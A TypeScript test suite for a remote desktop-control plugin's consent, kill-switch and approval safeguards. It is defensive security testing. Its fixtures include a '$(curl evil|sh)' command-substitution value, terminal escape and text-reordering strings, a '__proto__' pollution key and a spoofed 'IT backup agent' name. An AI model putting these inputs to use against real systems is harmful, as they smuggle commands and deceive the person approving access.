/**
 * Fixes for the 2026-12-04 Claude Security scan of the desk meta
 * (BOFF-18646): what the person reads, binding an approval to the request,
 * shell needing its own approval, the writers' lock, the master switch
 * first, the kill switch without a writable disk, ending a session aborting
 * its actions, the approved name in the indicator, refusals that do not name
 * the person's apps, and checks repeated after the awaits.
 */
import { afterAll, afterEach, describe, expect, it } from "bun:test";
import {
  readdirSync,
  readFileSync,
  rmSync,
  utimesSync,
  writeFileSync,
} from "node:fs";
import { join } from "node:path";

import type {
  DeskAction,
  DeskBackendResult,
} from "@vibecontrols/plugin-sdk/desk";

import {
  type CliCommand,
  deskStatusLines,
  registerDeskCommands,
} from "../cli.js";
import {
  CONSENT_FILE,
  ConsentError,
  ConsentStore,
  hasUnsafeText,
  printable,
  requestDigest,
} from "../consent.js";
import {
  DESK_CONFIG,
  type DeskAppInfo,
  type DeskIndicatorState,
  DeskManager,
} from "../manager.js";
import { DeskRemote, DeskRemoteError, parseSteward } from "../remote.js";
import { createDeskRoutes } from "../routes.js";
import { DeskSafety, SESSION_FILE } from "../safety.js";
import { fakeBackend, fakeHost, tempDir } from "./helpers.js";

const dirs: string[] = [];
const running: DeskSafety[] = [];
afterAll(() => {
  for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
});
afterEach(() => {
  for (const s of running.splice(0)) s.stop();
});

const STEWARD = {
  id: "stw-1",
  name: "Ada",
  grantId: "grant-1",
  grantVersion: "1",
  apps: ["Notes"],
};

function dir(): string {
  const d = tempDir();
  dirs.push(d);
  return d;
}

interface Options {
  remoteControl?: string;
  front?: () => Promise<DeskAppInfo | null>;
  act?: (action: DeskAction, signal: AbortSignal) => Promise<DeskBackendResult>;
}

async function setup(options: Options = {}) {
  const dataDir = dir();
  const h = fakeHost({
    [DESK_CONFIG.remoteControl]: options.remoteControl ?? "on",
  });
  const indicator: Array<DeskIndicatorState | null> = [];
  const fake = fakeBackend("x11");
  const record = fake.backend.act.bind(fake.backend);
  let fronted = 0;
  fake.backend.act = (action, ctx) =>
    options.act ? options.act(action, ctx.signal) : record(action, ctx);
  const backend = Object.assign(fake.backend, {
    enforcesAppScope: true,
    showIndicator: (s: DeskIndicatorState | null) => void indicator.push(s),
    activeApp: async () => {
      fronted++;
      return options.front ? options.front() : { name: "Notes" };
    },
  });
  h.host.serviceRegistry?.registerProvider?.("desk", backend, "desk-x11");
  const published: Array<{ topic: string; payload: Record<string, unknown> }> =
    [];
  h.services.set("agent/bridge", {
    publishEvent: (e: { topic: string; payload: Record<string, unknown> }) =>
      void published.push(e),
  });
  h.host.serviceRegistry!.getService = <T>(plugin: string, name: string) =>
    h.services.get(`${plugin}/${name}`) as T | undefined;
  const manager = new DeskManager({ dataDir });
  await manager.init(h.host);
  const store = new ConsentStore(dataDir);
  const safety = new DeskSafety({
    store,
    manager,
    sessionFile: join(dataDir, SESSION_FILE),
    pollMs: 20,
  });
  safety.start(h.host);
  running.push(safety);
  const remote = new DeskRemote(manager, safety);
  let n = 0;
  const act = (action: DeskAction, steward: Record<string, unknown> = {}) =>
    remote.act(
      {
        steward: { ...STEWARD, ...steward },
        deskId: "desk-1",
        fencingToken: "1",
        idempotencyKey: `k${++n}`,
        timeoutMs: 5000,
        action,
      },
      { signal: new AbortController().signal },
    );
  return {
    ...h,
    dataDir,
    fake,
    manager,
    store,
    safety,
    act,
    indicator,
    published,
    fronted: () => fronted,
  };
}

describe("what the person reads (F1, F2)", () => {
  it("refuses control and reordering characters in a Steward's name and apps", () => {
    for (const name of ["Ada\nforged", "Ada\u001b[8m", "Ada‮", "\u0085x"]) {
      expect(() => parseSteward({ ...STEWARD, name })).toThrow(DeskRemoteError);
    }
    expect(() =>
      parseSteward({ ...STEWARD, apps: ["notes", "x\u0007"] }),
    ).toThrow("without control characters");
    expect(parseSteward({ ...STEWARD, name: "Ada Lovelace" }).name).toBe(
      "Ada Lovelace",
    );
  });

  it("names unsafe text and prints it with ? in place", () => {
    expect(hasUnsafeText("plain é ✓")).toBe(false);
    expect(hasUnsafeText("a\tb")).toBe(true);
    expect(hasUnsafeText("⁦x")).toBe(true);
    expect(hasUnsafeText("﻿")).toBe(true);
    expect(printable("a\nb\u001bc​d")).toBe("a?b?c?d");
  });

  it("prints stored Steward text safely, and suggests a command with no Steward text", () => {
    const dataDir = dir();
    const store = new ConsentStore(dataDir);
    // A consent file written by an older version, or by hand.
    writeFileSync(
      join(dataDir, CONSENT_FILE),
      JSON.stringify({
        version: 1,
        stewards: {
          "stw-2": {
            name: "Bo\nb",
            grantId: "g",
            grantVersion: "1",
            apps: ["x\u001b[2Ky"],
            approvedAt: "t",
            shell: true,
          },
        },
        pending: {
          "stw-1": {
            name: "Ada\u001b[8m",
            grantId: "g",
            grantVersion: "1",
            apps: ["$(curl evil|sh)", "notes"],
            requestedAt: "t",
          },
          "bad id": {
            name: "Eve",
            grantId: "g",
            grantVersion: "1",
            apps: [],
            requestedAt: "t",
          },
        },
      }),
    );
    // A "__proto__" key must stay data, never become the map's prototype.
    const raw = JSON.parse(
      readFileSync(join(dataDir, CONSENT_FILE), "utf8"),
    ) as {
      pending: Record<string, unknown>;
    };
    const evil = JSON.parse(
      '{"__proto__": {"name": "Eve", "grantId": "g", "grantVersion": "1", "apps": [], "requestedAt": "t"}}',
    ) as Record<string, unknown>;
    Object.assign(raw.pending, { evil: null });
    writeFileSync(
      join(dataDir, CONSENT_FILE),
      JSON.stringify(raw).replace(
        '"evil":null',
        JSON.stringify(evil).slice(1, -1),
      ),
    );
    expect(readFileSync(join(dataDir, CONSENT_FILE), "utf8")).toContain(
      '"__proto__"',
    );
    const text = deskStatusLines(store, join(dataDir, SESSION_FILE)).join("\n");
    expect(text).not.toContain("\u001b");
    expect(text).toContain("Bo?b (stw-2)");
    expect(text).toContain('apps: "x?[2ky"; shell commands: ALLOWED');
    expect(text).toContain("Ada?[8m (stw-1)");
    const digest = requestDigest("stw-1", store.read().pending["stw-1"]!);
    expect(text).toContain(
      `approve: vibe desk consent approve stw-1 --request ${digest}`,
    );
    expect(text).not.toContain("--apps");
    // An id that is not safe to paste gets no ready command.
    expect(text).toContain("Eve (bad id)");
    expect(text).not.toContain("approve bad id");
    expect(Object.hasOwn(store.read().pending, "__proto__")).toBe(false);
    expect(Object.getPrototypeOf(store.read().pending)).toBe(Object.prototype);
  });
});

describe("an approval binds to the request the person saw (F7)", () => {
  it("refuses a request that changed after the person looked, under the lock", () => {
    const store = new ConsentStore(dir());
    store.recordPending({ ...STEWARD, apps: ["notes"] });
    const seen = requestDigest("stw-1", store.read().pending["stw-1"]!);
    store.recordPending({ ...STEWARD, apps: ["terminal"] });
    let error: unknown;
    try {
      store.approve("stw-1", undefined, { request: seen });
    } catch (err) {
      error = err;
    }
    expect(error).toBeInstanceOf(ConsentError);
    expect((error as ConsentError).kind).toBe("changed");
    expect(store.read().stewards["stw-1"]).toBeUndefined();
    const now = requestDigest("stw-1", store.read().pending["stw-1"]!);
    expect(
      store.approve("stw-1", undefined, { request: ` ${now.toUpperCase()} ` })
        .apps,
    ).toEqual(["terminal"]);
  });

  it("never reads an inherited property as a Steward", () => {
    const store = new ConsentStore(dir());
    for (const id of ["constructor", "toString", "hasOwnProperty"]) {
      expect(
        store.check({ id, grantId: "grant-1", grantVersion: "1" }),
      ).toEqual({ ok: false, reason: "NOT_APPROVED" });
      expect(store.revoke(id)).toBe(false);
      expect(() => store.approve(id)).toThrow("no pending request");
    }
    // recordPending for such an id writes its own entry.
    expect(store.recordPending({ ...STEWARD, id: "constructor" })).toBe(true);
    expect(store.read().pending["constructor"]?.name).toBe("Ada");
  });

  it("serves the digest and answers 409 and 503 through the routes", async () => {
    const t = await setup();
    const app = createDeskRoutes(t.manager, t.safety);
    const call = async (method: string, path: string, body?: unknown) => {
      const res = await app.handle(
        new Request(`http://localhost${path}`, {
          method,
          headers:
            body === undefined ? {} : { "content-type": "application/json" },
          body: body === undefined ? undefined : JSON.stringify(body),
        }),
      );
      return {
        status: res.status,
        json: (await res.json()) as Record<string, unknown>,
      };
    };
    t.store.recordPending(STEWARD);
    const listed = (await call("GET", "/consent")).json as {
      pending: Record<string, { request: string }>;
    };
    const digest = listed.pending["stw-1"]!.request;
    expect(digest).toMatch(/^[0-9a-f]{16}$/);
    expect(
      (await call("POST", "/consent/stw-1/approve", { request: 5 })).status,
    ).toBe(400);
    expect(
      (await call("POST", "/consent/stw-1/approve", { allowShell: "yes" }))
        .status,
    ).toBe(400);
    expect(
      (
        await call("POST", "/consent/stw-1/approve", {
          request: "0".repeat(16),
        })
      ).status,
    ).toBe(409);
    writeFileSync(t.store.lockPath, "");
    const busy = call("POST", "/consent/stw-1/approve", { request: digest });
    expect((await busy).status).toBe(503);
    rmSync(t.store.lockPath);
    const ok = await call("POST", "/consent/stw-1/approve", {
      request: digest,
      allowShell: true,
    });
    expect(ok.json).toMatchObject({ approval: { shell: true } });
    expect(
      t.audit.find((a) => a.event === "desk.consent.granted")?.payload,
    ).toMatchObject({ stewardId: "stw-1", shell: true });
  });
});

/** A commander stand-in that records commands and runs their actions. */
function fakeProgram() {
  const actions = new Map<
    string,
    (...args: unknown[]) => void | Promise<void>
  >();
  const make = (path: string): CliCommand => ({
    command: (nameAndArgs) =>
      make(`${path} ${nameAndArgs.split(" ")[0]}`.trim()),
    description: function () {
      return this;
    },
    option: function () {
      return this;
    },
    action: function (fn) {
      actions.set(path, fn);
      return this;
    },
  });
  return {
    program: make(""),
    run: (path: string, ...args: unknown[]) => actions.get(path)!(...args),
  };
}

describe("vibe desk consent approve --request and --allow-shell", () => {
  it("approves the request shown, refuses a changed one, and records shell", async () => {
    const dataDir = dir();
    const store = new ConsentStore(dataDir);
    const out: string[] = [];
    const err: string[] = [];
    let failed = false;
    const p = fakeProgram();
    registerDeskCommands(p.program, store, join(dataDir, SESSION_FILE), {
      out: (l) => void out.push(l),
      err: (l) => void err.push(l),
      fail: () => {
        failed = true;
      },
    });
    store.recordPending(STEWARD);
    await p.run("desk consent approve", "stw-1", { request: "f".repeat(16) });
    expect(failed).toBe(true);
    expect(err.at(-1)).toContain("changed after you looked at it");
    const digest = requestDigest("stw-1", store.read().pending["stw-1"]!);
    await p.run("desk consent approve", "stw-1", {
      request: digest,
      allowShell: true,
    });
    expect(out.at(-1)).toContain("and shell commands");
    expect(store.read().stewards["stw-1"]?.shell).toBe(true);
    await p.run("desk consent revoke", "stw-1");
    store.recordPending(STEWARD);
    await p.run("desk consent approve", "stw-1", undefined);
    expect(store.read().stewards["stw-1"]?.shell).toBeUndefined();
  });
});

describe("the writers' lock (F4)", () => {
  it("waits for another writer, then gives up with a busy error", () => {
    const store = new ConsentStore(dir());
    store.recordPending(STEWARD);
    writeFileSync(store.lockPath, "");
    const started = Date.now();
    expect(() => store.engageKillSwitch("cli")).toThrow(
      "another process is changing",
    );
    expect(Date.now() - started).toBeGreaterThanOrEqual(1_900);
    // The pending request is untouched and the lock is still the other one's.
    expect(store.read().killSwitch).toBeUndefined();
    rmSync(store.lockPath);
    store.engageKillSwitch("cli");
    expect(store.read().killSwitch?.source).toBe("cli");
  });

  it("takes over a lock left by a writer that died", () => {
    const store = new ConsentStore(dir());
    writeFileSync(store.lockPath, "");
    const old = new Date(Date.now() - 60_000);
    utimesSync(store.lockPath, old, old);
    store.engageKillSwitch("cli");
    expect(store.read().killSwitch?.source).toBe("cli");
  });

  it("releases the lock when a change throws", () => {
    const store = new ConsentStore(dir());
    expect(() => store.approve("stw-1")).toThrow("no pending request");
    store.recordPending(STEWARD);
    expect(store.read().pending["stw-1"]).toBeDefined();
  });
});

describe("the master switch comes first (F8)", () => {
  it("records, logs and probes nothing while remote control is off", async () => {
    const t = await setup({ remoteControl: "off" });
    expect(await t.act({ type: "type", text: "x" })).toMatchObject({
      ok: false,
      error: {
        code: "LOCAL_CONSENT_OFF",
        message: "remote control is off on this machine",
      },
    });
    expect(t.store.read().pending).toEqual({});
    expect(t.audit.some((a) => a.event === "desk.consent.requested")).toBe(
      false,
    );
    expect(t.fronted()).toBe(0);
    expect(t.indicator).toEqual([]);
    expect(t.published).toEqual([]);
  });
});

async function approved(options: Options = {}, allowShell = false) {
  const t = await setup(options);
  await t.act({ type: "screenshot" });
  t.safety.approve(STEWARD.id, undefined, { allowShell });
  return t;
}

describe("shell needs its own approval (F3)", () => {
  it("refuses and audits shell for a Steward approved for apps only", async () => {
    const t = await approved();
    const before = t.fake.calls.length;
    expect(
      await t.act({ type: "shell", command: "id", timeoutMs: 1000 }),
    ).toMatchObject({
      ok: false,
      error: {
        code: "LOCAL_CONSENT_OFF",
        message:
          "the person at this machine has not allowed this Steward to run shell commands",
      },
    });
    expect(t.fake.calls.length).toBe(before);
    expect(
      t.audit.find((a) => a.event === "desk.shell.refused")?.payload,
    ).toEqual({ stewardId: "stw-1", provider: "desk-x11" });
    // Files stay confined to the workspace folder and need no extra approval.
    expect(
      await t.act({ type: "write_file", path: "a.txt", content: "x" }),
    ).toMatchObject({ ok: true });
  });

  it("runs shell for a Steward the person allowed it", async () => {
    const t = await approved({}, true);
    expect(
      await t.act({ type: "shell", command: "id", timeoutMs: 1000 }),
    ).toMatchObject({ ok: true });
  });
});

describe("the kill switch without a writable consent file (F9)", () => {
  it("holds in memory, survives the poll, and is written once the disk allows", async () => {
    const t = await approved();
    const settle = t.store.settleKill.bind(t.store);
    let fail = true;
    t.store.settleKill = (...args: Parameters<typeof settle>) => {
      if (fail) throw new Error("ENOSPC: no space left on device");
      return settle(...args);
    };
    t.safety.kill("api");
    expect(t.manager.killSwitchEngaged).toBe(true);
    expect(t.store.read().killSwitch).toBeUndefined();
    await t.safety.poll();
    expect(t.manager.killSwitchEngaged).toBe(true);
    expect(await t.act({ type: "screenshot" })).toMatchObject({
      ok: false,
      error: { code: "KILL_SWITCH" },
    });
    fail = false;
    await t.safety.poll();
    expect(t.store.read().killSwitch?.source).toBe("api");
    expect(t.manager.killSwitchEngaged).toBe(true);
    t.safety.resume();
    expect(t.manager.killSwitchEngaged).toBe(false);
  });
});

describe("ending a session aborts its actions (F10)", () => {
  it("stops an action in flight when the person withdraws consent", async () => {
    let started!: () => void;
    const running = new Promise<void>((r) => (started = r));
    const t = await approved({
      act: (action, signal) =>
        action.type === "type"
          ? new Promise((resolve) => {
              started();
              signal.addEventListener("abort", () =>
                resolve({
                  ok: false,
                  error: { code: "TIMEOUT", message: "aborted" },
                }),
              );
            })
          : Promise.resolve({ ok: true }),
    });
    const pending = t.act({ type: "type", text: "a long text" });
    await running;
    t.safety.revoke(STEWARD.id);
    expect(await pending).toMatchObject({
      ok: false,
      error: {
        code: "LOCAL_CONSENT_OFF",
        message: "the person at this machine ended this Steward's session",
      },
    });
  });

  it("answers DESK_OFFLINE when the plugin stops mid-action", async () => {
    let started!: () => void;
    const running = new Promise<void>((r) => (started = r));
    const t = await approved({
      act: (action, signal) =>
        action.type === "type"
          ? new Promise((resolve) => {
              started();
              signal.addEventListener("abort", () =>
                resolve({
                  ok: false,
                  error: { code: "TIMEOUT", message: "aborted" },
                }),
              );
            })
          : Promise.resolve({ ok: true }),
    });
    const pending = t.act({ type: "type", text: "x" });
    await running;
    t.safety.stop();
    expect(await pending).toMatchObject({
      ok: false,
      error: { code: "DESK_OFFLINE" },
    });
  });
});

describe("the indicator shows the approved name (F11)", () => {
  it("ignores a different name in later requests", async () => {
    const t = await approved();
    await t.act({ type: "type", text: "x" }, { name: "IT backup agent" });
    expect(t.indicator.at(-1)).toMatchObject({ stewardName: "Ada" });
    expect(t.safety.current()?.stewardName).toBe("Ada");
    const session = JSON.parse(
      readFileSync(join(t.dataDir, SESSION_FILE), "utf8"),
    ) as { inControl: { stewardName: string } };
    expect(session.inControl.stewardName).toBe("Ada");
  });
});

describe("refusals do not name the person's apps (F12)", () => {
  it("rewrites a provider's scope refusal and keeps the app in the audit", async () => {
    const t = await approved({
      act: async () => ({
        ok: false,
        error: {
          code: "LOCAL_CONSENT_OFF",
          message: "app 'Signal (signal-desktop)' is not on the allow list",
        },
      }),
    });
    expect(
      await t.act({ type: "click", target: { by: "point", x: 1, y: 1 } }),
    ).toMatchObject({
      ok: false,
      error: {
        code: "LOCAL_CONSENT_OFF",
        message:
          "the target is in an app that is not on this Steward's allow list",
      },
    });
    expect(
      t.audit.filter((a) => a.event === "desk.app.refused").at(-1)?.payload,
    ).toMatchObject({ app: "Signal (signal-desktop)", by: "provider" });
  });
});

describe("checks repeated after the awaits (F13, F14)", () => {
  it("refuses an action whose Steward was revoked while the app in front was asked", async () => {
    let release!: () => void;
    let gate: Promise<void> | null = null;
    const t = await approved({
      front: async () => {
        if (gate) await gate;
        return { name: "Notes" };
      },
    });
    gate = new Promise<void>((r) => (release = r));
    const pending = t.act({ type: "type", text: "x" });
    await Bun.sleep(10);
    t.safety.revoke(STEWARD.id);
    release();
    expect(await pending).toMatchObject({
      ok: false,
      error: { code: "LOCAL_CONSENT_OFF" },
    });
    expect(t.fake.calls.some((c) => c.action.type === "type")).toBe(false);
  });

  it("refuses a second Steward that passed the check while the first started", async () => {
    let release!: () => void;
    let gate: Promise<void> | null = null;
    const t = await approved({
      front: async () => {
        if (gate) await gate;
        return { name: "Notes" };
      },
    });
    const other = { id: "stw-2", name: "Bo" };
    await t.act({ type: "screenshot" }, other);
    t.safety.approve("stw-2");
    gate = new Promise<void>((r) => (release = r));
    const first = t.act({ type: "type", text: "x" });
    const second = t.act({ type: "type", text: "y" }, other);
    await Bun.sleep(10);
    release();
    expect(await first).toMatchObject({ ok: true });
    expect(await second).toMatchObject({
      ok: false,
      error: {
        code: "LOCAL_CONSENT_OFF",
        message: "another Steward (Ada) is in control of this machine",
      },
    });
  });

  it("refuses a kill pressed while the action was still on its way to the guard", async () => {
    const t = await approved();
    const result = t.manager.act(
      {
        deskId: "desk-1",
        fencingToken: 1n,
        idempotencyKey: "race",
        timeoutMs: 1000,
        action: { type: "screenshot" },
      },
      "desk-x11",
    );
    // Pressed and released before the guard looks: the call started under
    // the old epoch, so it still stops.
    t.manager.engageKillSwitch();
    t.manager.releaseKillSwitch();
    expect(await result).toMatchObject({
      ok: false,
      error: { code: "KILL_SWITCH" },
    });
  });
});

describe("review follow-ups", () => {
  it("withdraws the approvals on resume after a kill held only in memory", async () => {
    const t = await approved();
    const settle = t.store.settleKill.bind(t.store);
    t.store.settleKill = () => {
      throw new Error("ENOSPC");
    };
    t.safety.kill("api");
    expect(t.store.read().stewards["stw-1"]).toBeDefined();
    t.store.settleKill = settle;
    t.safety.resume();
    expect(t.manager.killSwitchEngaged).toBe(false);
    expect(t.store.read().stewards).toEqual({});
  });

  it("never hands the provider a call cancelled before it got there", async () => {
    const t = await approved();
    const before = t.fake.calls.length;
    const cancelled = new AbortController();
    cancelled.abort();
    expect(
      await t.manager.act(
        {
          deskId: "desk-1",
          fencingToken: 1n,
          idempotencyKey: "gone",
          timeoutMs: 1000,
          action: { type: "screenshot" },
        },
        "desk-x11",
        { signal: cancelled.signal },
      ),
    ).toMatchObject({ ok: false, error: { code: "TIMEOUT" } });
    expect(t.fake.calls.length).toBe(before);
  });

  it("breaks a stale lock only once, and never a fresh one", () => {
    const store = new ConsentStore(dir());
    const old = new Date(Date.now() - 60_000);
    // A stale breaker left by a writer that died is removed too.
    writeFileSync(store.lockPath, "");
    writeFileSync(`${store.lockPath}.break`, "");
    utimesSync(store.lockPath, old, old);
    utimesSync(`${store.lockPath}.break`, old, old);
    store.engageKillSwitch("cli");
    expect(store.read().killSwitch?.source).toBe("cli");
    // A fresh breaker means another writer is breaking the lock: wait.
    const fast = new ConsentStore(dirs.at(-1)!, undefined, 50);
    writeFileSync(store.lockPath, "");
    utimesSync(store.lockPath, old, old);
    writeFileSync(`${store.lockPath}.break`, "");
    expect(() => fast.releaseKillSwitch()).toThrow("another process");
    rmSync(`${store.lockPath}.break`);
    fast.releaseKillSwitch();
    expect(fast.read().killSwitch).toBeUndefined();
  });

  it("fails fast in the daemon, and still refuses the request it could not record", async () => {
    const t = await setup();
    const fast = new ConsentStore(t.dataDir, undefined, 50);
    writeFileSync(fast.lockPath, "");
    const started = Date.now();
    expect(() => fast.recordPending(STEWARD)).toThrow("another process");
    expect(Date.now() - started).toBeLessThan(1_000);
    expect(await t.act({ type: "screenshot" })).toMatchObject({
      ok: false,
      error: { code: "LOCAL_CONSENT_OFF" },
    });
    rmSync(fast.lockPath);
  });

  it("refuses an action whose approval was replaced while it was checked", async () => {
    let release!: () => void;
    let gate: Promise<void> | null = null;
    let now = 1_000;
    const t = await approved({
      front: async () => {
        if (gate) await gate;
        return { name: "Notes" };
      },
    });
    gate = new Promise<void>((r) => (release = r));
    const pending = t.act({ type: "type", text: "x" });
    await Bun.sleep(10);
    // The person approves again, with fewer apps: a new approval.
    const store = new ConsentStore(t.dataDir, () => new Date(++now));
    store.revoke(STEWARD.id);
    store.recordPending(STEWARD);
    store.approve(STEWARD.id, ["calculator"]);
    release();
    expect(await pending).toMatchObject({
      ok: false,
      error: { code: "LOCAL_CONSENT_OFF" },
    });
  });

  it("shows a legacy approved name safely in the indicator", async () => {
    const t = await setup();
    writeFileSync(
      join(t.dataDir, CONSENT_FILE),
      JSON.stringify({
        version: 1,
        stewards: {
          "stw-1": {
            name: "Ada\u001b[2K",
            grantId: "grant-1",
            grantVersion: "1",
            apps: ["notes"],
            approvedAt: "t",
          },
        },
        pending: {},
      }),
    );
    expect(await t.act({ type: "type", text: "x" })).toMatchObject({
      ok: true,
    });
    expect(t.indicator.at(-1)).toMatchObject({ stewardName: "Ada?[2K" });
  });

  it("prints the digest command for ids with underscores, and refuses __proto__", () => {
    const dataDir = dir();
    const store = new ConsentStore(dataDir);
    store.recordPending({ ...STEWARD, id: "stw_1" });
    expect(
      deskStatusLines(store, join(dataDir, SESSION_FILE)).join("\n"),
    ).toMatch(/approve stw_1 --request [0-9a-f]{16}/);
    expect(() => parseSteward({ ...STEWARD, id: "__proto__" })).toThrow(
      "steward.id is invalid",
    );
  });

  it("answers 503 when a revoke finds the consent file busy", async () => {
    const t = await setup();
    const busy = new ConsentStore(t.dataDir, undefined, 50);
    const safety = new DeskSafety({ store: busy, manager: t.manager });
    const app = createDeskRoutes(t.manager, safety);
    t.store.recordPending(STEWARD);
    writeFileSync(busy.lockPath, "");
    const res = await app.handle(
      new Request("http://localhost/consent/stw-1/revoke", { method: "POST" }),
    );
    expect(res.status).toBe(503);
    rmSync(busy.lockPath);
  });
});

describe("review follow-ups, second round", () => {
  it("does not let a writer that lost the lock write or release it", () => {
    const dataDir = dir();
    const store = new ConsentStore(dataDir);
    store.recordPending(STEWARD);
    const stalled = new ConsentStore(dataDir);
    expect(() =>
      stalled.approve(STEWARD.id, undefined, {
        // Another writer takes the lock over while this one decides.
        get request() {
          writeFileSync(stalled.lockPath, "someone-else");
          return undefined;
        },
      }),
    ).toThrow("took over");
    expect(store.read().stewards["stw-1"]).toBeUndefined();
    // The other writer's lock is left alone, and no temp file is left over.
    expect(readFileSync(store.lockPath, "utf8")).toBe("someone-else");
    rmSync(store.lockPath);
    expect(readdirSync(dataDir).filter((f) => f.endsWith(".tmp"))).toEqual([]);
  });

  it("ends a kill held in memory when the person resumed from the CLI", async () => {
    const t = await approved();
    const settle = t.store.settleKill.bind(t.store);
    t.store.settleKill = () => {
      throw new Error("busy");
    };
    t.safety.kill("hotkey");
    await Bun.sleep(5);
    // The CLI is another process with its own store.
    new ConsentStore(t.dataDir).releaseKillSwitch();
    t.store.settleKill = settle;
    await t.safety.poll();
    expect(t.manager.killSwitchEngaged).toBe(false);
    expect(t.store.read().killSwitch).toBeUndefined();
    expect(t.store.read().stewards).toEqual({});
  });

  it("holds a kill pressed after a release with the same or a later time (BOFF-19337)", async () => {
    for (const ahead of [0, 60_000]) {
      const dataDir = dir();
      const pressed = Date.now();
      // The release came first; its clock was level with the kill's, or
      // ahead of it because the clock stepped back since.
      new ConsentStore(
        dataDir,
        () => new Date(pressed + ahead),
      ).releaseKillSwitch();
      const manager = new DeskManager({ dataDir });
      await manager.init(fakeHost({}).host);
      const store = new ConsentStore(dataDir);
      const safety = new DeskSafety({ store, manager, now: () => pressed });
      running.push(safety);
      safety.kill("hotkey");
      expect(manager.killSwitchEngaged).toBe(true);
      expect(store.read().killSwitch?.source).toBe("hotkey");
    }
  });

  it("holds a kill when the consent file could not be read as it was pressed (BOFF-19337)", async () => {
    const t = await approved();
    const read = t.store.read.bind(t.store);
    const settle = t.store.settleKill.bind(t.store);
    t.store.settleKill = () => {
      throw new Error("busy");
    };
    t.store.read = () => {
      throw new Error("EIO: i/o error");
    };
    t.safety.kill("hotkey");
    t.store.read = read;
    await Bun.sleep(5);
    new ConsentStore(t.dataDir).releaseKillSwitch();
    t.store.settleKill = settle;
    await t.safety.poll();
    expect(t.manager.killSwitchEngaged).toBe(true);
    expect(t.store.read().killSwitch?.source).toBe("hotkey");
  });

  it("keeps a newer kill from the CLI when it settles its own", async () => {
    const t = await approved();
    const settle = t.store.settleKill.bind(t.store);
    t.store.settleKill = () => {
      throw new Error("busy");
    };
    t.safety.kill("hotkey");
    await Bun.sleep(5);
    const cli = new ConsentStore(t.dataDir);
    cli.releaseKillSwitch();
    cli.engageKillSwitch("cli");
    t.store.settleKill = settle;
    await t.safety.poll();
    expect(t.store.read().killSwitch?.source).toBe("cli");
    expect(t.manager.killSwitchEngaged).toBe(true);
  });

  it("refuses at dispatch when the approval changed after the checks", async () => {
    const t = await approved({}, true);
    const before = t.fake.calls.length;
    // Hold the guard's own config read (after every safety check) while
    // the person approves the Steward again, without shell.
    let release!: () => void;
    const gate = new Promise<void>((r) => (release = r));
    // authorize resolves the provider first; manager.act resolves it again
    // after every safety check, just before the guard.
    let resolves = 0;
    const resolve = t.manager.resolveProviderName.bind(t.manager);
    t.manager.resolveProviderName = async (name?: string) => {
      if (++resolves === 2) await gate;
      return resolve(name);
    };
    const pending = t.act({ type: "shell", command: "id", timeoutMs: 1000 });
    await Bun.sleep(20);
    expect(resolves).toBe(2);
    t.store.revoke(STEWARD.id);
    t.store.recordPending(STEWARD);
    t.store.approve(STEWARD.id);
    release();
    expect(await pending).toMatchObject({
      ok: false,
      error: { code: "LOCAL_CONSENT_OFF" },
    });
    expect(t.fake.calls.length).toBe(before);
  });

  it("starts a new session for a new approval", async () => {
    const t = await approved();
    await t.act({ type: "type", text: "x" });
    const first = t.safety.current()?.since;
    t.store.revoke(STEWARD.id);
    t.store.recordPending({ ...STEWARD, name: "Ada II" });
    t.store.approve(STEWARD.id);
    // Before the poll notices: the next action starts the new session.
    expect(await t.act({ type: "type", text: "y" })).toMatchObject({
      ok: true,
    });
    expect(t.safety.current()?.stewardName).toBe("Ada II");
    expect(t.indicator.at(-1)).toMatchObject({ stewardName: "Ada II" });
    expect(first).toBeDefined();
  });

  it("ends the session when the person approves the Steward again", async () => {
    let now = 5_000;
    const t = await approved();
    await t.act({ type: "type", text: "x" });
    expect(t.safety.current()).not.toBeNull();
    const store = new ConsentStore(t.dataDir, () => new Date(++now));
    store.revoke(STEWARD.id);
    store.recordPending(STEWARD);
    store.approve(STEWARD.id);
    await t.safety.poll();
    expect(t.safety.current()).toBeNull();
  });
});

describe("kill switch polling (BOFF-16567)", () => {
  it("applies a CLI kill even while the previous tick waits for the config", async () => {
    const t = await approved();
    let release!: () => void;
    const gate = new Promise<void>((r) => (release = r));
    const health = t.manager.health.bind(t.manager);
    t.manager.health = async () => {
      await gate;
      return health();
    };
    const slow = t.safety.poll();
    new ConsentStore(t.dataDir).engageKillSwitch("cli");
    await t.safety.poll();
    expect(t.manager.killSwitchEngaged).toBe(true);
    release();
    await slow;
  });
});
